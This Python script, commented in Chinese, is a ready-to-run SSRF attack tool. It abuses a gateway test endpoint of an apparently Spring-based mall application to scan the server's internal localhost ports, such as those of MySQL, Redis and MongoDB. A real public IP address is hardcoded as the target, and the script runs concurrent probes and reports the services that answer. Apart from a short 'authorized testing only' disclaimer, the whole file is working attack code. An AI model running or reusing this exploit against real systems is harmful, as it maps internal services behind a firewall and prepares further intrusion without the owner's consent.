"""
API 7 - 服务端请求伪造（SSRF）攻击脚本

目标：利用网关 mall-gateway 暴露的测试接口：
  GET /gateway/test/backend/{port}
该接口由服务端使用 WebClient 请求 http://localhost:{port}/actuator/health，
从而导致攻击者可控端口的服务端请求（SSRF to 127.0.0.1）。

参数已在代码中硬编码于 CONFIG，可直接运行：
  python3 ssrf_attack.py

注意：仅用于授权测试，请勿用于未授权环境。
"""

import time
import json
import requests
import concurrent.futures
from typing import List, Tuple, Dict, Any


# 硬编码配置
CONFIG = {
    # 网关基地址（不要带 /app 前缀）
    "BASE_URL": "http://8.155.35.211:8090",
    # 指定端口列表（优先使用）；若为空且 RANGE 有值，则使用范围；两者都为空则用默认常见端口
    "PORTS": [80, 443, 8080, 8081, 8085, 8090, 3306, 6379, 11211, 27017],
    # 端口范围，格式为 (start, end) 或 None，例如 (1, 10000)
    "RANGE": None,
    # 并发线程数
    "THREADS": 16,
    # 请求超时（秒）
    "TIMEOUT": 6.0,
    # 是否以 JSON 输出结果
    "JSON_OUTPUT": False,
}


def build_target(base_url: str, port: int) -> str:
    base = base_url.rstrip('/')
    return f"{base}/gateway/test/backend/{port}"


def probe_port(base_url: str, port: int, timeout: float = 6.0) -> Tuple[int, Dict[str, Any]]:
    url = build_target(base_url, port)
    try:
        r = requests.get(url, timeout=timeout)
        status = r.status_code
        body = {}
        try:
            body = r.json()
        except Exception:
            body = {"raw": r.text[:300]}
        return port, {
            "ok": True,
            "http_status": status,
            "body": body
        }
    except Exception as e:
        return port, {
            "ok": False,
            "error": str(e)
        }


def parse_ports_from_config(ports_list: List[int], range_tuple) -> List[int]:
    ports: List[int] = []
    if ports_list:
        for p in ports_list:
            try:
                ports.append(int(p))
            except Exception:
                pass
    elif range_tuple and isinstance(range_tuple, tuple) and len(range_tuple) == 2:
        try:
            start = int(range_tuple[0])
            end = int(range_tuple[1])
            if start <= end:
                ports.extend(list(range(start, end + 1)))
        except Exception:
            pass
    if not ports:
        # 常见端口 + mall 微服务常见端口
         ports = [80, 443, 8080, 8081, 8085, 8090, 7001, 9000, 8888, 3306, 6379, 11211, 27017]
    ports = sorted(set([p for p in ports if 1 <= p <= 65535]))
    return ports


def main():
    base_url = CONFIG["BASE_URL"]
    ports = parse_ports_from_config(CONFIG.get("PORTS"), CONFIG.get("RANGE"))
    threads = max(1, min(128, int(CONFIG.get("THREADS", 16))))
    timeout = float(CONFIG.get("TIMEOUT", 6.0))
    json_output = bool(CONFIG.get("JSON_OUTPUT", False))

    print(f"目标: {base_url}  端口数量: {len(ports)}  并发: {threads}")
    start_ts = time.time()

    results: Dict[int, Dict[str, Any]] = {}
    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as executor:
        futures = [executor.submit(probe_port, base_url, p, timeout) for p in ports]
        for fut in concurrent.futures.as_completed(futures):
            port, res = fut.result()
            results[port] = res
            if not json_output:
                if res.get('ok'):
                    body = res.get('body') or {}
                    status = res.get('http_status')
                    # 尝试提取 service 的健康状态字段
                    summary = None
                    if isinstance(body, dict):
                        summary = body.get('status') or body.get('message') or body.get('body')
                    print(f"[+] {port} -> HTTP {status}  body: {str(summary)[:120]}")
                else:
                    print(f"[*] {port} -> ERROR {res.get('error')}")

    cost = time.time() - start_ts

    # 输出JSON报告（原始）
    if json_output:
        ordered = {p: results[p] for p in sorted(results.keys())}
        print(json.dumps({
            "target": base_url,
            "ports": sorted(list(results.keys())),
            "duration_sec": round(cost, 2),
            "results": ordered
        }, ensure_ascii=False, indent=2))
    else:
        ok_count = len([1 for v in results.values() if v.get('ok')])
        print(f"完成，成功响应: {ok_count}/{len(results)}，耗时: {cost:.2f}s")


if __name__ == '__main__':
    main()


